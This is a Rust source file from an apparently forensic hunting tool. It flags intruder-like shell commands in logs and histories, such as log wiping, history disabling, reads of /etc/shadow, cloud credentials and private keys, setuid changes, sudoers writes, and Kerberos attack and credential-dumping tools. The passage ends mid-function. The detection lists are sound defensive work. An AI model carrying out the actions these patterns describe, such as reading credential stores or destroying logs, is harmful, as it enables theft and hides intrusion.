//! What a command line does that an intruder does: destroying logs, reading keys and
//! credential stores, raising privileges, running encoded code, enumerating a directory,
//! roasting Kerberos tickets, moving to other hosts, fetching and running code.
//!
//! The persistence hunter asks "does this start-up entry run something suspicious". This asks
//! the wider question of every command the evidence holds, wherever it was recorded: shell
//! histories, sudo logs, audit `EXECVE` records, process accounting, process listings, cron
//! and systemd commands.
//!
//! The line is read as a shell would (see `hunt_checks::segments`), so quoting, `sudo`, `env`
//! and `sh -c` do not hide the command. Every test names a concrete action; none fires on a
//! program name alone unless the program has no other use.

use crate::hunt_checks::{base_name, is_interpreter, segments, starts_with_temp, suspicious_command, Segment};
use serde::Serialize;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, clap::ValueEnum)]
#[serde(rename_all = "lowercase")]
pub enum Level {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Level {
    pub fn as_str(self) -> &'static str {
        match self {
            Level::Info => "info",
            Level::Low => "low",
            Level::Medium => "medium",
            Level::High => "high",
            Level::Critical => "critical",
        }
    }

    pub fn parse(text: &str) -> Option<Level> {
        Some(match text.to_ascii_lowercase().as_str() {
            "info" | "informational" => Level::Info,
            "low" => Level::Low,
            "medium" => Level::Medium,
            "high" => Level::High,
            "critical" => Level::Critical,
            _ => return None,
        })
    }
}

/// How sure the test is that the action is what it looks like.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Confidence {
    Low,
    Medium,
    High,
}

/// One thing a command does.
#[derive(Clone, Debug, PartialEq)]
pub struct Hit {
    pub id: &'static str,
    pub category: &'static str,
    pub level: Level,
    pub confidence: Confidence,
    pub technique: &'static str,
    pub tactic: &'static str,
    pub title: &'static str,
    /// Why this command matched, in words.
    pub why: String,
    /// What to look at to confirm or dismiss it.
    pub validate: &'static str,
}

const ANTI_FORENSICS: &str = "anti-forensics";
const CREDENTIAL_ACCESS: &str = "credential-access";
const PRIVILEGE: &str = "privilege-modification";
const ENCODED: &str = "encoded-execution";
const DISCOVERY: &str = "discovery";
const LATERAL: &str = "lateral-movement";
const EXECUTION: &str = "download-execute";

const EVASION: &str = "Defense Evasion";
const CRED: &str = "Credential Access";
const PRIVESC: &str = "Privilege Escalation";
const PERSIST: &str = "Persistence";
const EXEC: &str = "Execution";
const DISC: &str = "Discovery";
const LAT: &str = "Lateral Movement";
const IMPACT: &str = "Impact";

/// Directories whose bulk deletion is the destruction of a system or of its logs.
const SYSTEM_ROOTS: [&str; 12] =
    ["/", "/var", "/etc", "/home", "/root", "/boot", "/usr", "/opt", "/srv", "/lib", "/bin", "/sbin"];
const LOG_ROOTS: [&str; 6] = ["/var/log", "/var/adm", "/var/audit", "/var/run/log", "/var/account", "/var/spool/mail"];
const LOG_FILES: [&str; 7] = ["wtmp", "btmp", "utmp", "lastlog", "faillog", "utmpx", "wtmpx"];
const HISTORY_FILES: [&str; 9] = [
    ".bash_history",
    ".zsh_history",
    ".sh_history",
    ".history",
    ".ash_history",
    ".python_history",
    ".mysql_history",
    ".psql_history",
    "fish_history",
];
/// Programs that read, copy, pack or send the file they are given.
const READERS: [&str; 30] = [
    "cat", "less", "more", "head", "tail", "tac", "nl", "strings", "xxd", "od", "hexdump", "base64", "base32", "cp",
    "scp", "rsync", "tar", "zip", "gzip", "7z", "dd", "curl", "wget", "nc", "ncat", "openssl", "vi", "vim", "nano",
    "view",
];
const SEARCHERS: [&str; 8] = ["grep", "egrep", "fgrep", "rg", "ag", "ack", "find", "findstr"];
const LOG_DAEMONS: [&str; 8] =
    ["auditd", "rsyslog", "rsyslogd", "syslog-ng", "syslog", "systemd-journald", "journald", "osqueryd"];

fn path_of(word: &str) -> String {
    let word = word.trim_start_matches(['<', '>', '=']).trim_start_matches("file://");
    let word = word.split_once('=').filter(|(key, _)| key.starts_with("--")).map_or(word, |(_, value)| value);
    crate::hunt_checks::resolve_path(word).to_ascii_lowercase()
}

fn under(path: &str, dir: &str) -> bool {
    path == dir || path.strip_prefix(dir).is_some_and(|rest| rest.starts_with('/'))
}

fn file_name(path: &str) -> &str {
    path.trim_end_matches('/').rsplit('/').next().unwrap_or(path)
}

fn is_log_path(path: &str) -> bool {
    LOG_ROOTS.iter().any(|dir| under(path, dir)) || LOG_FILES.contains(&file_name(path))
}

fn is_history_path(path: &str) -> bool {
    HISTORY_FILES.contains(&file_name(path))
}

/// A private key, by where it lives or what it is called. Public halves are not keys to steal.
fn is_private_key(path: &str) -> bool {
    let name = file_name(path);
    if name.ends_with(".pub") || name.ends_with(".crt") || name.ends_with(".cer") || name.ends_with(".csr") {
        return false;
    }
    let ssh_user_key = path.contains("/.ssh/")
        && (name.starts_with("id_") || name == "identity" || name.ends_with("_rsa") || name.ends_with("_ed25519"));
    let host_key = name.starts_with("ssh_host_") && name.ends_with("_key");
    let by_suffix = [".pem", ".key", ".p12", ".pfx", ".jks", ".keystore", ".ppk", ".kdbx", ".p8"]
        .iter()
        .any(|suffix| name.ends_with(suffix));
    let by_place = under(path, "/etc/ssl/private") || under(path, "/etc/pki/tls/private") || path.contains("/.gnupg/");
    ssh_user_key || host_key || by_suffix || by_place || name == "krb5.keytab" || name.ends_with(".keytab")
}

/// A file whose whole purpose is to hold credentials.
fn credential_store(path: &str) -> Option<&'static str> {
    let name = file_name(path);
    let stores: [(&str, &str); 22] = [
        ("/etc/shadow", "the password hashes"),
        ("/etc/gshadow", "the group password hashes"),
        ("/etc/master.passwd", "the password hashes"),
        ("/etc/security/passwd", "the password hashes"),
        ("/etc/security/opasswd", "the old password hashes"),
        ("/.aws/credentials", "AWS access keys"),
        ("/.azure/accesstokens.json", "Azure tokens"),
        ("/.config/gcloud/credentials.db", "Google Cloud credentials"),
        ("/.kube/config", "a kubeconfig"),
        ("/.docker/config.json", "registry credentials"),
        ("/.netrc", "saved logins"),
        ("/.git-credentials", "saved Git logins"),
        ("/.pgpass", "PostgreSQL passwords"),
        ("/.my.cnf", "MySQL credentials"),
        ("/.vault-token", "a Vault token"),
        ("/etc/krb5.keytab", "the host's Kerberos keys"),
        ("/var/lib/sss/db", "the SSSD credential cache"),
        ("/var/lib/sss/secrets", "the SSSD secrets store"),
        ("/etc/sssd/sssd.conf", "the SSSD configuration"),
        ("/etc/sudoers", "the sudo rules"),
        ("/proc/kcore", "kernel memory"),
        ("/etc/security/user", "the account attributes"),
    ];
    if let Some((_, what)) =
        stores.iter().find(|(needle, _)| path == *needle || path.ends_with(needle) || under(path, needle))
    {
        return Some(what);
    }
    // Application credential stores: JBoss/WildFly Elytron and the Java keystores beside them.
    if name.ends_with(".cs.store") || name.contains("credential-store") || name == "vault.keystore" {
        return Some("an application credential store");
    }
    if name.starts_with("krb5cc_") || path.contains("/tmp/krb5cc") {
        return Some("a Kerberos ticket cache");
    }
    None
}

/// The targets of output redirections in a segment's words, with whether each appends.
fn redirects(words: &[String]) -> Vec<(bool, String)> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < words.len() {
        let word = &words[i];
        let stripped = word.trim_start_matches(|c: char| c.is_ascii_digit() || c == '&');
        if let Some(rest) = stripped.strip_prefix(">>") {
            let target = if rest.is_empty() { words.get(i + 1).cloned().unwrap_or_default() } else { rest.to_string() };
            out.push((true, target));
        } else if let Some(rest) = stripped.strip_prefix('>') {
            let rest = rest.trim_start_matches('|');
            let target = if rest.is_empty() { words.get(i + 1).cloned().unwrap_or_default() } else { rest.to_string() };
            out.push((false, target));
        }
        i += 1;
    }
    out.retain(|(_, target)| !target.is_empty() && !target.starts_with('&'));
    out
}

/// The arguments of a segment that are not options.
fn operands(segment: &Segment) -> impl Iterator<Item = &str> {
    segment.args().iter().map(String::as_str).filter(|w| !w.starts_with('-') && !w.starts_with('>'))
}

fn has_flag(segment: &Segment, short: char, long: &str) -> bool {
    segment.args().iter().any(|w| {
        w == long
            || (w.starts_with('-')
                && !w.starts_with("--")
                && w.chars().skip(1).all(char::is_alphabetic)
                && w.contains(short))
    })
}

fn hit(
    id: &'static str,
    category: &'static str,
    level: Level,
    confidence: Confidence,
    technique: &'static str,
    tactic: &'static str,
    title: &'static str,
    why: String,
    validate: &'static str,
) -> Hit {
    Hit { id, category, level, confidence, technique, tactic, title, why, validate }
}

const VALIDATE_LOGS: &str = "Compare the first event of each log with the coverage report; check the file \
    times of the log directory in the bodyfile; look for the same command in audit, sudo and process-accounting records";
const VALIDATE_KEYS: &str = "Treat the key or credential as exposed: find where it is trusted (authorized_keys, \
    known services), look for its use from other addresses after this time, and rotate it";
const VALIDATE_PRIV: &str = "Find the file in the bodyfile (mode, owner, change time) and check what ran it \
    afterwards; compare with the package's own file modes";
const VALIDATE_ENCODED: &str = "Decode the payload offline and read it; look for the files and connections it \
    names in the same time span";
const VALIDATE_AD: &str = "Ask the directory team for the matching Kerberos (4769, 4768) and LDAP query events \
    from this host's address; treat any account whose ticket or hash was obtained as exposed";
const VALIDATE_LATERAL: &str = "Check the named target for a logon from this host at this time (SMB, WinRM, SSH) \
    and for the service or task the tool creates";
const VALIDATE_EXEC: &str = "Find the fetched or dropped file (suspicious-files, bodyfile), hash it, and look for \
    the address in proxy, DNS and network records";

fn anti_forensics(segments: &[Segment], out: &mut Vec<Hit>) {
    for segment in segments {
        let name = segment.name();
        let paths: Vec<String> = operands(segment).map(path_of).collect();
        match name.as_str() {
            "find" => {
                let deletes = segment.args().iter().any(|w| w == "-delete")
                    || segment.args().windows(2).any(|w| {
                        ["-exec", "-execdir", "-ok"].contains(&w[0].as_str())
                            && ["rm", "shred", "unlink"].contains(&base_name(&w[1]).as_str())
                    });
                // The start points of `find` come before its first expression.
                let roots: Vec<String> = segment
                    .args()
                    .iter()
                    .take_while(|w| !w.starts_with('-') && *w != "(" && *w != "!")
                    .map(|w| path_of(w))
                    .collect();
                // `-mtime +2`, `-mmin +360`: only what is at least an hour old is deleted.
                let aged = segment.args().windows(2).any(|w| {
                    let minutes = match w[0].as_str() {
                        "-mtime" | "-ctime" | "-atime" => 1440,
                        "-mmin" | "-cmin" | "-amin" => 1,
                        _ => return false,
                    };
                    w[1].strip_prefix('+').and_then(|n| n.parse::<u64>().ok()).is_some_and(|n| n * minutes >= 60)
                });
                if deletes {
                    if let Some(root) = roots.iter().find(|r| is_log_path(r)).filter(|_| aged) {
                        out.push(hit(
                            "command-log-retention",
                            ANTI_FORENSICS,
                            Level::Low,
                            Confidence::Low,
                            "T1070.002",
                            EVASION,
                            "Command deletes old log files",
                            format!(
                                "`find` deletes what it finds under the log directory {root}, but only files at \
                                 least an hour old: that is how log retention is done, and it leaves the most recent \
                                 records in place"
                            ),
                            VALIDATE_LOGS,
                        ));
                    } else if let Some(root) = roots.iter().find(|r| is_log_path(r)) {
                        out.push(hit(
                            "command-log-destruction",
                            ANTI_FORENSICS,
                            Level::Critical,
                            Confidence::High,
                            "T1070.002",
                            EVASION,
                            "Command deletes log files",
                            format!("`find` deletes what it finds under the log directory {root}"),
                            VALIDATE_LOGS,
                        ));
                    } else if let Some(root) = roots.iter().find(|r| SYSTEM_ROOTS.contains(&r.as_str())) {
                        out.push(hit(
                            "command-system-destruction",
                            ANTI_FORENSICS,
                            Level::Critical,
                            Confidence::High,
                            "T1485",
                            IMPACT,
                            "Command deletes files across a system directory",
                            format!(
                                "`find` deletes what it finds under {root}, which holds the system's logs and state"
                            ),
                            VALIDATE_LOGS,
                        ));
                    }
                }
            }
            "rm" | "shred" | "unlink" | "wipe" | "srm" => {
                let recursive =
                    name != "rm" || has_flag(segment, 'r', "--recursive") || has_flag(segment, 'R', "--recursive");
                let no_preserve = segment.args().iter().any(|w| w == "--no-preserve-root");
                let wild_root = |p: &str| {
                    // `rm -rf *` is whatever directory the shell was in, not the root.
                    let dir = p.trim_end_matches(['*', '/']);
                    let dir = if dir.is_empty() { "/" } else { dir };
                    p.starts_with('/') && (p.ends_with('*') || recursive) && SYSTEM_ROOTS.contains(&dir)
                };
                if let Some(path) = paths.iter().find(|p| is_history_path(p)) {
                    out.push(hit(
                        "command-history-cleared",
                        ANTI_FORENSICS,
                        Level::High,
                        Confidence::High,
                        "T1070.003",
                        EVASION,
                        "Command removes a shell history",
                        format!("`{name}` removes the history file {path}"),
                        VALIDATE_LOGS,
                    ));
                } else if let Some(path) = paths.iter().find(|p| is_log_path(p)) {
                    out.push(hit(
                        "command-log-destruction",
                        ANTI_FORENSICS,
                        Level::Critical,
                        Confidence::High,
                        "T1070.002",
                        EVASION,
                        "Command deletes log files",
                        format!("`{name}` removes {path}, which is a log or a log directory"),
                        VALIDATE_LOGS,
                    ));
                } else if let Some(path) = paths.iter().find(|p| wild_root(p)).filter(|_| recursive || no_preserve) {
                    out.push(hit(
                        "command-system-destruction",
                        ANTI_FORENSICS,
                        Level::Critical,
                        Confidence::High,
                        "T1485",
                        IMPACT,
                        "Command deletes files across a system directory",
                        format!("`{name}` removes {path} and what is below it"),
                        VALIDATE_LOGS,
                    ));
                }
            }
            "truncate" => {
                if let Some(path) = paths.iter().find(|p| is_log_path(p) || is_history_path(p)) {
                    out.push(log_truncated(path));
                }
            }
            "history" => {
                if segment.args().iter().any(|w| w == "-c" || w == "-w" && false) {
                    out.push(hit(
                        "command-history-cleared",
                        ANTI_FORENSICS,
                        Level::High,
                        Confidence::High,
                        "T1070.003",
                        EVASION,
                        "Command clears the shell history",
                        "`history -c` clears the session's history before it is written".into(),
                        VALIDATE_LOGS,
                    ));
                }
            }
            "unset" => {
                if segment.args().iter().any(|w| w == "HISTFILE" || w == "HISTFILESIZE" || w == "HISTSIZE") {
                    out.push(history_disabled("`unset` removes the history settings of the session".into()));
                }
            }
            "set" => {
                if segment.args().windows(2).any(|w| w[0] == "+o" && w[1] == "history") {
                    out.push(history_disabled("`set +o history` stops the shell recording commands".into()));
                }
            }
            "ln" => {
                let to_null = paths.iter().any(|p| p == "/dev/null");
                if let Some(path) = paths.iter().find(|p| to_null && (is_history_path(p) || is_log_path(p))) {
                    out.push(history_disabled(format!("{path} is made a link to /dev/null, so nothing is recorded")));
                }
            }
            "touch" => {
                let stamped = segment.args().iter().any(|w| {
                    ["-t", "-d", "-r", "--date", "--reference"].contains(&w.as_str())
                        || w.starts_with("--date=")
                        || w.starts_with("--reference=")
                });
                if stamped {
                    out.push(hit(
                        "command-timestomp",
                        ANTI_FORENSICS,
                        Level::Medium,
                        Confidence::Medium,
                        "T1070.006",
                        EVASION,
                        "Command sets a file's times by hand",
                        "`touch` is given the time to set (-t, -d or -r) rather than the current time".into(),
                        "Compare the file's modification time with its change time in the bodyfile: `touch` \
                         cannot set the change time, so a change time later than the modification time shows it",
                    ));
                }
            }
            "systemctl" | "service" | "rc-service" | "initctl" => {
                let stops = segment.args().iter().any(|w| ["stop", "disable", "mask", "kill"].contains(&w.as_str()));
                let daemon =
                    segment.args().iter().map(|w| w.trim_end_matches(".service")).find(|w| LOG_DAEMONS.contains(w));
                if let (true, Some(daemon)) = (stops, daemon) {
                    out.push(logging_impaired(format!("the logging service {daemon} is stopped or disabled")));
                }
            }
            "auditctl" => {
                let off = segment.args().windows(2).any(|w| w[0] == "-e" && w[1] == "0");
                if off || segment.args().iter().any(|w| w == "-D") {
                    out.push(logging_impaired("`auditctl` turns auditing off or deletes every audit rule".into()));
                }
            }
            "setenforce" => {
                if segment.args().iter().any(|w| w == "0" || w.eq_ignore_ascii_case("permissive")) {
                    out.push(logging_impaired("`setenforce 0` puts SELinux in permissive mode".into()));
                }
            }
            "journalctl" if segment.args().iter().any(|w| w.starts_with("--vacuum-")) => {
                out.push(hit(
                    "command-log-destruction",
                    ANTI_FORENSICS,
                    Level::High,
                    Confidence::Medium,
                    "T1070.002",
                    EVASION,
                    "Command deletes journal entries",
                    "`journalctl --vacuum-*` removes archived journal files".into(),
                    VALIDATE_LOGS,
                ));
            }
            _ => {}
        }
        // `> /var/log/auth.log`, `cat /dev/null > ~/.bash_history`: emptying by redirection.
        for (append, target) in redirects(&segment.words) {
            let target = path_of(&target);
            if !append && (is_log_path(&target) || is_history_path(&target)) && target != "/dev/null" {
                out.push(log_truncated(&target));
            }
        }
        // `HISTFILE=/dev/null`, `export HISTSIZE=0`.
        for word in &segment.words {
            let Some((key, value)) = word.split_once('=') else { continue };
            let off = match key {
                "HISTFILE" => value.is_empty() || value == "/dev/null",
                "HISTSIZE" | "HISTFILESIZE" => value == "0",
                _ => false,
            };
            if off {
                out.push(history_disabled(format!("`{word}` stops the shell keeping a history")));
            }
        }
    }
}

fn log_truncated(path: &str) -> Hit {
    let history = is_history_path(path);
    hit(
        if history { "command-history-cleared" } else { "command-log-destruction" },
        ANTI_FORENSICS,
        if history { Level::High } else { Level::Critical },
        Confidence::High,
        if history { "T1070.003" } else { "T1070.002" },
        EVASION,
        if history { "Command empties a shell history" } else { "Command empties a log file" },
        format!("{path} is emptied (truncated or overwritten by a redirection)"),
        VALIDATE_LOGS,
    )
}

fn history_disabled(why: String) -> Hit {
    hit(
        "command-history-disabled",
        ANTI_FORENSICS,
        Level::High,
        Confidence::High,
        "T1562.003",
        EVASION,
        "Command stops the shell recording its history",
        why,
        "Commands after this one are not in the history: use audit, sudo and process-accounting records for the \
         rest of the session",
    )
}

fn logging_impaired(why: String) -> Hit {
    hit(
        "command-logging-impaired",
        ANTI_FORENSICS,
        Level::High,
        Confidence::Medium,
        "T1562.001",
        EVASION,
        "Command turns off logging or a security control",
        why,
        "Check the coverage report for a gap in that log after this time, and whether the service was started again",
    )
}

fn credential_access(segments: &[Segment], out: &mut Vec<Hit>) {
    for segment in segments {
        let name = segment.name();
        let paths: Vec<String> =
            segment.args().iter().filter(|w| !w.starts_with('-') || w.contains('=')).map(|w| path_of(w)).collect();
        let reads = READERS.contains(&name.as_str()) || is_interpreter(&name);
        if reads {
            if let Some(path) = paths.iter().find(|p| is_private_key(p)) {
                out.push(hit(
                    "command-private-key-access",
                    CREDENTIAL_ACCESS,
                    Level::High,
                    Confidence::Medium,
                    "T1552.004",
                    CRED,
                    "Command reads or copies a private key",
                    format!("`{name}` is given the private key {path}"),
                    VALIDATE_KEYS,
                ));
            }
            if let Some((path, what)) = paths.iter().find_map(|p| Some((p, credential_store(p)?))) {
                // An editor on sudoers is administration; reading the shadow file is not.
                let admin = path.ends_with("/etc/sudoers") && ["vi", "vim", "nano", "view"].contains(&name.as_str());
                if !admin {
                    out.push(hit(
                        "command-credential-store-access",
                        CREDENTIAL_ACCESS,
                        Level::High,
                        Confidence::Medium,
                        "T1552.001",
                        CRED,
                        "Command reads or copies a credential store",
                        format!("`{name}` is given {path}, which holds {what}"),
                        VALIDATE_KEYS,
                    ));
                }
            }
        }
        if SEARCHERS.contains(&name.as_str()) {
            let lower: Vec<String> = segment.args().iter().map(|w| w.to_ascii_lowercase()).collect();
            let wanted = [
                "password",
                "passwd",
                "passw",
                "cpassword",
                "secret",
                "api_key",
                "apikey",
                "token",
                "credential",
                "private key",
                "begin rsa",
                "aws_secret",
            ];
            let pattern = lower
                .iter()
                .find(|w| !w.starts_with('-') && !w.starts_with('/') && wanted.iter().any(|n| w.contains(n)));
            let recursive = name == "find"
                || name == "rg"
                || name == "ag"
                || lower.iter().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('r'))
                || lower.iter().any(|w| w == "--recursive");
            if let (Some(pattern), true) = (pattern, recursive) {
                let sysvol = lower.iter().any(|w| w.contains("sysvol") || w.contains("policies"));
                out.push(hit(
                    if sysvol { "command-sysvol-password-search" } else { "command-credential-search" },
                    CREDENTIAL_ACCESS,
                    if sysvol { Level::High } else { Level::Medium },
                    Confidence::Medium,
                    if sysvol { "T1552.006" } else { "T1552.001" },
                    CRED,
                    if sysvol {
                        "Command searches SYSVOL for passwords"
                    } else {
                        "Command searches files for credentials"
                    },
                    format!("`{name}` searches a file tree for `{pattern}`"),
                    VALIDATE_KEYS,
                ));
            }
        }
        match name.as_str() {
            "gcore" | "mimipenguin" | "mimipenguin.sh" | "lazagne" | "lazagne.py" | "linpeas" | "linpeas.sh"
            | "3snake" | "swap_digger" | "swap_digger.sh" => out.push(hit(
                "command-credential-dumping-tool",
                CREDENTIAL_ACCESS,
                Level::High,
                Confidence::Medium,
                "T1003.007",
                CRED,
                "Command runs a tool that dumps credentials from memory or disk",
                format!("`{name}` reads process memory or searches the system for credentials"),
                VALIDATE_KEYS,
            )),
            "gpp-decrypt" | "gpp-decrypt.py" | "get-gpppassword" | "get-gpppassword.py" | "gp3finder" => out.push(hit(
                "command-gpp-password-decrypt",
                CREDENTIAL_ACCESS,
                Level::High,
                Confidence::High,
                "T1552.006",
                CRED,
                "Command decrypts a Group Policy Preferences password",
                format!("`{name}` turns a `cpassword` value from SYSVOL into the plaintext password"),
                VALIDATE_AD,
            )),
            "unshadow" | "john" | "hashcat" => {
                let roast = segment.args().iter().any(|w| {
                    ["13100", "18200", "19600", "19700", "19800", "19900", "7500"].contains(&w.as_str())
                        || w.contains("krb5tgs")
                        || w.contains("krb5asrep")
                });
                out.push(hit(
                    if roast { "command-kerberos-ticket-cracking" } else { "command-password-cracking" },
                    CREDENTIAL_ACCESS,
                    Level::High,
                    Confidence::Medium,
                    if roast { "T1558.003" } else { "T1110.002" },
                    CRED,
                    if roast {
                        "Command cracks Kerberos tickets offline"
                    } else {
                        "Command cracks password hashes offline"
                    },
                    format!(
                        "`{name}` works on password hashes{}",
                        if roast { " in a Kerberos ticket mode" } else { "" }
                    ),
                    VALIDATE_AD,
                ));
            }
            _ => {}
        }
        // Reading a process's memory or its environment for secrets.
        if reads
            && paths.iter().any(|p| {
                p.starts_with("/proc/") && (p.ends_with("/mem") || p.ends_with("/environ") || p.ends_with("/maps"))
            })
        {
            out.push(hit(
                "command-process-memory-read",
                CREDENTIAL_ACCESS,
                Level::Medium,
                Confidence::Low,
                "T1003.007",
                CRED,
                "Command reads another process's memory or environment",
                format!("`{name}` is given a /proc/<pid>/mem, maps or environ file"),
                VALIDATE_KEYS,
            ));
        }
    }
}

/// True for a `chmod` mode that sets the setuid or setgid bit.
fn sets_id_bit(mode: &str) -> bool {
    if !mode.is_empty() && mode.chars().all(|c| c.is_ascii_digit()) {
        return mode.len() >= 4 && matches!(mode.as_bytes()[mode.len() - 4], b'2' | b'4' | b'6' | b'3' | b'5' | b'7');
    }
    mode.split(',').any(|part| {
        part.split_once(['+', '='])
            .is_some_and(|(who, bits)| bits.contains('s') && who.chars().all(|c| "ugoa".contains(c)))
    })
}

fn privilege(segments: &[Segment], out: &mut Vec<Hit>) {
    for segment in segments {
        let name = segment.name();
        let args = segment.args();
        match name.as_str() {
            "chmod" => {
                if let Some(mode) = args.iter().find(|w| sets_id_bit(w)) {
                    let target = operands(segment).filter(|w| *w != mode.as_str()).last().unwrap_or("");
                    let temp = starts_with_temp(target);
                    out.push(hit(
                        "command-setuid-bit",
                        PRIVILEGE,
                        if temp { Level::Critical } else { Level::High },
                        Confidence::High,
                        "T1548.001",
                        PRIVESC,
                        "Command sets the setuid or setgid bit on a file",
                        format!(
                            "`chmod {mode}` makes {} run with its owner's rights{}",
                            if target.is_empty() { "a file" } else { target },
                            if temp { ", and the file is in a temporary directory" } else { "" }
                        ),
                        VALIDATE_PRIV,
                    ));
                }
            }
            "setcap" => {
                let caps = args.iter().find(|w| w.to_ascii_lowercase().contains("cap_"));
                if let Some(caps) = caps.filter(|c| !c.ends_with("-r")) {
                    let strong = [
                        "cap_setuid",
                        "cap_setgid",
                        "cap_sys_admin",
                        "cap_dac_override",
                        "cap_dac_read_search",
                        "cap_sys_ptrace",
                        "cap_sys_module",
                        "=ep",
                        "+ep",
                    ]
                    .iter()
                    .any(|c| caps.to_ascii_lowercase().contains(c));
                    out.push(hit(
                        "command-file-capability",
                        PRIVILEGE,
                        if strong { Level::High } else { Level::Medium },
                        Confidence::High,
                        "T1548",
                        PRIVESC,
                        "Command gives a file Linux capabilities",
                        format!("`setcap {caps}` gives a program rights it keeps whoever runs it"),
                        VALIDATE_PRIV,
                    ));
                }
            }
            "chown" | "chgrp" => {
                let root =
                    args.iter().any(|w| w == "root" || w.starts_with("root:") || w == "0" || w.starts_with("0:"));
                let target = operands(segment).last().unwrap_or("");
                if root && (starts_with_temp(target) || target.contains("/home/")) {
                    out.push(hit(
                        "command-root-ownership",
                        PRIVILEGE,
                        Level::Medium,
                        Confidence::Medium,
                        "T1548.001",
                        PRIVESC,
                        "Command gives root ownership of a file in a user-writable place",
                        format!("`{name}` makes root the owner of {target}"),
                        VALIDATE_PRIV,
                    ));
                }
            }
            "usermod" | "gpasswd" | "adduser" | "useradd" => {
                let lower: Vec<String> = args.iter().map(|w| w.to_ascii_lowercase()).collect();
                let admin_group = lower.iter().any(|w| {
                    ["sudo", "wheel", "admin", "root", "adm"].iter().any(|g| w.split(',').any(|part| part == *g))
                });
                let uid0 = args.windows(2).any(|w| (w[0] == "-u" || w[0] == "--uid") && w[1] == "0")
                    || args.iter().any(|w| w == "-o" || w == "--non-unique");
                if uid0 {
                    out.push(hit(
                        "command-uid0-account",
                        PRIVILEGE,
                        Level::Critical,
                        Confidence::High,
                        "T1136.001",
                        PERSIST,
                        "Command creates or changes an account to UID 0",
                        format!("`{name}` gives an account the user id of root"),
                        "Find the account in passwd and shadow, when it was added (auth log, opasswd), and its logins since",
                    ));
                } else if admin_group && name != "useradd"
                    || admin_group
                        && lower.iter().any(|w| w == "-g" || w == "-ag" || w == "-G".to_ascii_lowercase().as_str())
                {
                    out.push(hit(
                        "command-admin-group-membership",
                        PRIVILEGE,
                        Level::High,
                        Confidence::Medium,
                        "T1098",
                        PERSIST,
                        "Command adds an account to an administrative group",
                        format!("`{name}` puts an account in a group that may use sudo or read the logs"),
                        "Check the group file and sudoers for the account, and whether the change was authorised",
                    ));
                } else if (name == "useradd" || name == "adduser") && operands(segment).next().is_some() {
                    out.push(hit(
                        "command-account-created",
                        PRIVILEGE,
                        Level::Medium,
                        Confidence::Medium,
                        "T1136.001",
                        PERSIST,
                        "Command creates a local account",
                        format!("`{name}` creates a local account"),
                        "Find the account in passwd, who created it (auth log), and its logins since",
                    ));
                }
            }
            _ => {}
        }
        for (append, target) in redirects(&segment.words) {
            let target = path_of(&target);
            let sudoers = target == "/etc/sudoers" || under(&target, "/etc/sudoers.d");
            let accounts = ["/etc/passwd", "/etc/shadow", "/etc/group"].contains(&target.as_str());
            let keys = target.ends_with("/.ssh/authorized_keys") || target.ends_with("/.ssh/authorized_keys2");
            if sudoers || accounts {
                out.push(hit(
                    if sudoers { "command-sudoers-write" } else { "command-account-file-write" },
                    PRIVILEGE,
                    Level::Critical,
                    Confidence::High,
                    if sudoers { "T1548.003" } else { "T1136.001" },
                    PRIVESC,
                    if sudoers { "Command writes to the sudo rules" } else { "Command writes to the account files" },
                    format!("output is {} {target}", if append { "appended to" } else { "written over" }),
                    "Read the file as collected; find the line that was added and what it grants",
                ));
            } else if keys {
                out.push(hit(
                    "command-authorized-key-added",
                    PRIVILEGE,
                    Level::High,
                    Confidence::High,
                    "T1098.004",
                    PERSIST,
                    "Command writes to an authorized_keys file",
                    format!("output is {} {target}", if append { "appended to" } else { "written over" }),
                    "Compare the keys in the file with those the account's owner knows; match the key's fingerprint \
                     against sshd log lines",
                ));
            }
        }
        if name == "tee" && operands(segment).map(path_of).any(|p| p == "/etc/sudoers" || under(&p, "/etc/sudoers.d")) {
            out.push(hit(
                "command-sudoers-write",
                PRIVILEGE,
                Level::Critical,
                Confidence::High,
                "T1548.003",
                PRIVESC,
                "Command writes to the sudo rules",
                "`tee` writes its input to a sudoers file".into(),
                "Read the file as collected; find the line that was added and what it grants",
            ));
        }
    }
}

/// Tools that enumerate a directory service, and the ones that take tickets or hashes from it.
fn directory_and_lateral(segments: &[Segment], flat: &str, out: &mut Vec<Hit>) {
    let lower = flat.to_ascii_lowercase();
    for segment in segments {
        let name = segment.name();
        // `python3 secretsdump.py ...`: the tool is the script the interpreter is given.
        let script = segment.runs().last().filter(|_| is_interpreter(&name)).map(base_name);
        let name = script.unwrap_or(name);
        let skip = usize::from(name != segment.name());
        let tool = name.trim_end_matches(".py").trim_start_matches("impacket-");
        let args: Vec<String> = segment
            .args()
            .iter()
            .filter(|w| !w.starts_with('-') || skip == 0)
            .skip(skip)
            .map(|w| w.to_ascii_lowercase())
            .collect();
        let protocol = args.iter().find(|w| !w.starts_with('-')).map(String::as_str).unwrap_or("");
        let (id, category, level, technique, tactic, title, validate): (&str, &str, Level, &str, &str, &str, &str) =
            match tool {
                "getuserspns" | "targetedkerberoast" | "kerberoast" => (
                    "command-kerberoasting",
                    DISCOVERY,
                    Level::High,
                    "T1558.003",
                    CRED,
                    "Command requests service tickets to crack (Kerberoasting)",
                    VALIDATE_AD,
                ),
                "getnpusers" => (
                    "command-asrep-roasting",
                    DISCOVERY,
                    Level::High,
                    "T1558.004",
                    CRED,
                    "Command requests AS-REP hashes of accounts without pre-authentication",
                    VALIDATE_AD,
                ),
                "kerbrute" | "rubeus" | "gettgt" | "getst" | "ticketer" | "tgsrepcrack" => (
                    "command-kerberos-attack-tool",
                    DISCOVERY,
                    Level::High,
                    "T1558",
                    CRED,
                    "Command runs a Kerberos attack tool",
                    VALIDATE_AD,
                ),
                "secretsdump" | "lsassy" | "ntdsutil" | "dcsync" => (
                    "command-domain-credential-dump",
                    LATERAL,
                    Level::Critical,
                    "T1003.006",
                    CRED,
                    "Command dumps credentials from a domain controller or a remote host",
                    VALIDATE_AD,
                ),
                "ldapsearch" | "ldapdomaindump" | "windapsearch" | "bloodhound-python" | "bloodhound"
                | "adidnsdump" | "ldeep" | "enum4linux" | "enum4linux-ng" | "rpcclient" | "getadusers"
                | "getadcomputers" | "findDelegation" | "finddelegation" | "certipy" | "lapsdumper" | "pywerview" => (
